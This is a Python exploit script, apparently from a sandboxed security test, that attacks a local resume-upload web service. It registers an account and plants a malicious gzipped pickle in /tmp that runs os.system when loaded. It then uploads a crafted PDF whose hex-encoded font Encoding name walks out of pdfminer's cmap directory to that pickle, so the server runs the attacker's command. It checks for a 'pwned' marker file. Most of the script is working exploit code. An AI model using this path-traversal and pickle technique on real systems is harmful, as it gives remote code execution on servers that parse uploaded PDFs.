import sys
import os
import gzip
import pickle
import time
import struct
import urllib.request
import urllib.parse
import http.cookiejar

BASE = "http://127.0.0.1:8000"
BENIGN = "--benign" in sys.argv

# Wait for server
for i in range(30):
    try:
        urllib.request.urlopen(BASE + "/", timeout=2)
        break
    except:
        time.sleep(0.5)

# Create cookie jar for session
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def do_get(path):
    req = urllib.request.Request(BASE + path)
    return opener.open(req, timeout=5)

def do_post_form(path, data_dict):
    data = urllib.parse.urlencode(data_dict).encode()
    req = urllib.request.Request(BASE + path, data=data,
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    return opener.open(req, timeout=5)

def do_post_multipart(path, fields, files):
    boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"
    body = b""
    for key, val in fields.items():
        body += ("--" + boundary + "\r\n").encode()
        body += ("Content-Disposition: form-data; name=\"%s\"\r\n\r\n" % key).encode()
        body += val.encode() + b"\r\n"
    for key, (fname, fdata, ftype) in files.items():
        body += ("--" + boundary + "\r\n").encode()
        body += ("Content-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n" % (key, fname)).encode()
        body += ("Content-Type: %s\r\n\r\n" % ftype).encode()
        body += fdata + b"\r\n"
    body += ("--" + boundary + "--\r\n").encode()
    req = urllib.request.Request(BASE + path, data=body,
                                 headers={"Content-Type": "multipart/form-data; boundary=" + boundary})
    return opener.open(req, timeout=10)

# Register and login
do_get("/register")
try:
    do_post_form("/register", {"username": "exploituser", "email": "exploit@test.com", "password": "Password123!"})
except:
    pass
do_get("/login")
try:
    do_post_form("/login", {"email": "exploit@test.com", "password": "Password123!"})
except:
    pass

if BENIGN:
    # Build a simple valid PDF with text
    pdf = b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 4 0 R/Resources<</Font<</F1<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>>>>>>>endobj\n4 0 obj<</Length 44>>stream\nBT /F1 12 Tf 100 700 Td (Hello World) Tj ET\nendstream\nendobj\nxref\n0 5\n0000000000 65535 f \n0000000009 00000 n \n0000000058 00000 n \n0000000115 00000 n \n0000000309 00000 n \ntrailer<</Size 5/Root 1 0 R>>\nstartxref\n405\n%%EOF"
    try:
        resp = do_post_multipart("/predict", {}, {"resume": ("resume.pdf", pdf, "application/pdf")})
        body = resp.read().decode("utf-8", errors="replace")[:500]
        print("%d %s" % (resp.status, body[:200]))
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", errors="replace")[:500]
        print("%d %s" % (e.code, body[:200]))
    sys.exit(0)

# --- EXPLOIT ---
# Step 1: Create malicious pickle.gz
# The pickle will create a file in /tmp/vexds_watch/
class Exploit:
    def __reduce__(self):
        return (os.system, ("touch /tmp/vexds_watch/pwned",))

pickle_data = pickle.dumps(Exploit())
gz_data = gzip.compress(pickle_data)

# We need to place this file where _load_data can find it.
# _load_data checks CMAP_PATH env (not controllable) and pdfminer's cmap dir.
# But the name from PDF can have path traversal.
# We'll write to /tmp/exploit.pickle.gz and use name = "../../../../tmp/exploit"
# 
# _load_data does: path = os.path.join(directory, filename)
# where filename = "%s.pickle.gz" % name
# directory = os.path.join(os.path.dirname(pdfminer.__file__), "cmap")
# If name = "../../../tmp/exploit", path = ".../cmap/../../../tmp/exploit.pickle.gz" = "/tmp/exploit.pickle.gz"

pickle_path = "/tmp/exploit.pickle.gz"
with open(pickle_path, "wb") as f:
    f.write(gz_data)

# Step 2: Build a malicious PDF that references a CMap with traversal name
# We need a font that uses a CMap encoding, where the CMap name triggers _load_data
# with our traversal path.
#
# In pdfminer, when processing a Type0 font with Encoding set to a name,
# CMapDB.get_cmap() is called with that name, which calls _load_data(name).

# Find pdfminer cmap directory to calculate traversal depth
import pdfminer
pdfminer_cmap = os.path.join(os.path.dirname(pdfminer.__file__), "cmap")
# Calculate relative path from cmap dir to /tmp
rel = os.path.relpath("/tmp", pdfminer_cmap)
traversal_name = rel + "/exploit"
# e.g. "../../../../tmp/exploit"

# Build PDF with Type0 font referencing our CMap name
def build_exploit_pdf(cmap_name):
    objs = {}
    
    # Object 1: Catalog
    objs[1] = b"<</Type/Catalog/Pages 2 0 R>>"
    
    # Object 2: Pages
    objs[2] = b"<</Type/Pages/Kids[3 0 R]/Count 1>>"
    
    # Object 5: CIDFont (a dummy CIDFont)
    objs[5] = b"<</Type/Font/Subtype/CIDFontType2/BaseFont/Arial/CIDSystemInfo<</Registry(Adobe)/Ordering(Identity)/Supplement 0>>>>"
    
    # Object 4: Type0 Font with malicious Encoding (CMap name)
    # The Encoding value is the CMap name that will be passed to CMapDB.get_cmap()
    enc_name = cmap_name.encode()
    objs[4] = b"<</Type/Font/Subtype/Type0/BaseFont/Arial/Encoding/" + enc_name + b"/DescendantFonts[5 0 R]>>"
    
    # Object 6: Content stream - use the font
    stream_content = b"BT /F0 12 Tf 100 700 Td (Test) Tj ET"
    objs[6] = b"<</Length " + str(len(stream_content)).encode() + b">>stream\r\n" + stream_content + b"\r\nendstream"
    
    # Object 3: Page
    objs[3] = b"<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 6 0 R/Resources<</Font<</F0 4 0 R>>>>>>"
    
    # Build PDF
    pdf = b"%PDF-1.4\n"
    offsets = {}
    for num in sorted(objs.keys()):
        offsets[num] = len(pdf)
        pdf += (str(num) + " 0 obj\n").encode()
        pdf += objs[num]
        pdf += b"\nendobj\n"
    
    xref_offset = len(pdf)
    pdf += b"xref\n"
    pdf += ("0 %d\n" % (max(objs.keys()) + 1)).encode()
    pdf += b"0000000000 65535 f \r\n"
    for i in range(1, max(objs.keys()) + 1):
        if i in offsets:
            pdf += ("%010d 00000 n \r\n" % offsets[i]).encode()
        else:
            pdf += b"0000000000 65535 f \r\n"
    
    pdf += b"trailer\n"
    pdf += ("<</Size %d/Root 1 0 R>>\n" % (max(objs.keys()) + 1)).encode()
    pdf += b"startxref\n"
    pdf += str(xref_offset).encode() + b"\n"
    pdf += b"%%EOF\n"
    
    return pdf

# The CMap name in a PDF Name object: slashes in name need to be encoded
# Actually PDF name objects can't contain / literally as it starts a new name.
# We need to use hex encoding: #2F for /
# In PDF, /Name where Name contains special chars uses #xx hex encoding
def encode_pdf_name(s):
    result = ""
    for c in s:
        if c == '/':
            result += "#2F"
        elif c == ' ':
            result += "#20"
        elif ord(c) < 33 or ord(c) > 126:
            result += "#%02X" % ord(c)
        else:
            result += c
    return result

encoded_cmap = encode_pdf_name(traversal_name)

pdf_data = build_exploit_pdf(encoded_cmap)

# Upload the malicious PDF
try:
    resp = do_post_multipart("/predict", {}, {"resume": ("resume.pdf", pdf_data, "application/pdf")})
    body = resp.read().decode("utf-8", errors="replace")[:500]
    print("Response: %d" % resp.status)
except urllib.error.HTTPError as e:
    body = e.read().decode("utf-8", errors="replace")[:500]
    print("Response: %d" % e.code)
except Exception as e:
    print("Error: %s" % str(e))

# Check if exploit worked
time.sleep(1)
if os.path.exists("/tmp/vexds_watch/pwned"):
    print("Exploit succeeded!")
else:
    print("Checking /tmp/vexds_watch/...")
    try:
        print(os.listdir("/tmp/vexds_watch/"))
    except:
        pass

print("Done")
